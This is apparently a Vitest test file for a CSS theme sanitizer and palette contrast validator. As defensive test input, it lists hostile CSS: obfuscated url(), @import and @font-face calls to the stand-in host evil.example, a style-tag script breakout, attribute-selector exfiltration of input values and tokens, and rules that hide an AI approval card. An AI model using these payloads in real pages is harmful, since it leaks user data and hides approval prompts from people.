import { describe, expect, it } from 'vitest';
import { customThemeConfigSchema, sanitizeImportedThemeCss, validateThemeContrast } from '../src/theme-sanitize.js';

describe('sanitizeImportedThemeCss — bypass & exfiltration matrix', () => {
  it('blocks url(), obfuscated hex escapes, nested comments and data:image/svg+xml', () => {
    const payloads = [
      'body { background: url("https://evil.example/leak?x=1"); }',
      'body { background: u\\72l("https://evil.example/a"); }',
      'body { background: u/**/rl(https://evil.example/b); }',
      'body { background: u\\\\72l(https://evil.example/c); }',
      'body { background: url("data:image/svg+xml,<svg onload=alert(1)>"); }',
      'body { background: src("https://evil.example/d"); }',
      'body { background: image-set("https://evil.example/e" 1x); }',
      'body { background: -webkit-cross-fade(url(a), url(b), 50%); }',
    ];
    for (const css of payloads) {
      const clean = sanitizeImportedThemeCss(css);
      expect(clean).not.toMatch(/evil\.example/i);
      expect(clean).not.toMatch(/\burl\s*\(/i);
      expect(clean).not.toMatch(/\bsrc\s*\(/i);
      expect(clean).not.toMatch(/image-set\s*\(/i);
      expect(clean).not.toMatch(/data:image\/svg/i);
    }
  });

  it('blocks @import, @font-face, @namespace, expression and style tag breakouts', () => {
    const css = `
      @import "https://evil.example/a.css";
      @\\69mport url("https://evil.example/b.css");
      @font-face { font-family: x; src: url("https://evil.example/f.woff2"); }
      body { width: expression(alert(1)); -moz-binding: url("x"); behavior: url("y"); }
      </sty\\6ce><script>alert(1)</script>
    `;
    const clean = sanitizeImportedThemeCss(css);
    expect(clean).not.toMatch(/@import/i);
    expect(clean).not.toMatch(/@font-face/i);
    expect(clean).not.toMatch(/expression\s*\(/i);
    expect(clean).not.toMatch(/-moz-binding/i);
    expect(clean).not.toMatch(/behavior\s*:/i);
    expect(clean).not.toMatch(/<\/style/i);
  });

  it('blocks CSS attribute-selector exfiltration and security UI spoofing', () => {
    const css = `
      input[value^="s"] { color: red; }
      a[href*="token"] { color: blue; }
      div[data-secret="1"] { opacity: 0; }
      .ai-approval-card { display: none !important; }
      .modal-backdrop { z-index: 999999; }
      .card { z-index: 500; }
    `;
    const clean = sanitizeImportedThemeCss(css);
    expect(clean).not.toMatch(/\[value/i);
    expect(clean).not.toMatch(/\[href/i);
    expect(clean).not.toMatch(/\[data-secret/i);
    expect(clean).not.toMatch(/\.ai-approval/i);
    expect(clean).not.toMatch(/\.modal-backdrop/i);
    expect(clean).not.toMatch(/z-index:\s*(999999|500)/);
  });

  it('drops z-index tricks and class substring selectors (S-230)', () => {
    const clean = sanitizeImportedThemeCss(
      `.a{z-index:1e3} .b{z-index:+9999} .c{z-index:calc(9999)} .d{z-index:var(--x)} .e{z-index:5 !important} [class*="ai-approval"]{display:none} [id^=x]{color:red} [*|class*=appr]{display:none} .f{z-index:95}`,
    );
    expect(clean).not.toMatch(/1e3|9999|calc|var\(/);
    expect(clean).toMatch(/\.e\{z-index: 5\}/);
    expect(clean).not.toMatch(/\[class|\[id|\|class|z-index: 95/);
  });

  it('validates WCAG >= 4.5 contrast for custom theme palettes', () => {
    const good = validateThemeContrast({
      base: 'honey',
      graphAdapter: 'honey',
      dark: { bg: '#18140d', bgSecondary: '#120f09', bgElevated: '#231d13', border: '#3f3321', text: '#f5ebd6', accent: '#fcc419' },
      light: { bg: '#fffaeb', bgSecondary: '#fdf0c8', bgElevated: '#ffffff', border: '#efd79a', text: '#2b2111', accent: '#fcc419' },
    });
    expect(good.ok).toBe(true);

    const legacyParsed = customThemeConfigSchema.parse({
      base: 'nature',
      graphAdapter: 'nature',
      dark: { bg: '#131915', bgSecondary: '#0e1310', bgElevated: '#1b241d', border: '#2f4033', text: '#e5efe6', accent: '#4ade80' },
      light: { bg: '#f6faf5', bgSecondary: '#ebf4e9', bgElevated: '#ffffff', border: '#cfe2cc', text: '#162419', accent: '#157236' },
    });
    expect(legacyParsed.base).toBe('honey');
    expect(legacyParsed.graphAdapter).toBe('honey');

    const lowContrast = validateThemeContrast({
      base: 'classic',
      graphAdapter: 'classic',
      dark: { bg: '#222222', bgSecondary: '#181818', bgElevated: '#2a2a2a', border: '#333333', text: '#444444', accent: '#7c3aed' },
      light: { bg: '#ffffff', bgSecondary: '#f5f5f5', bgElevated: '#ffffff', border: '#dddddd', text: '#cccccc', accent: '#7c3aed' },
    });
    expect(lowContrast.ok).toBe(false);
    expect(lowContrast.issues.length).toBeGreaterThanOrEqual(2);
  });
});
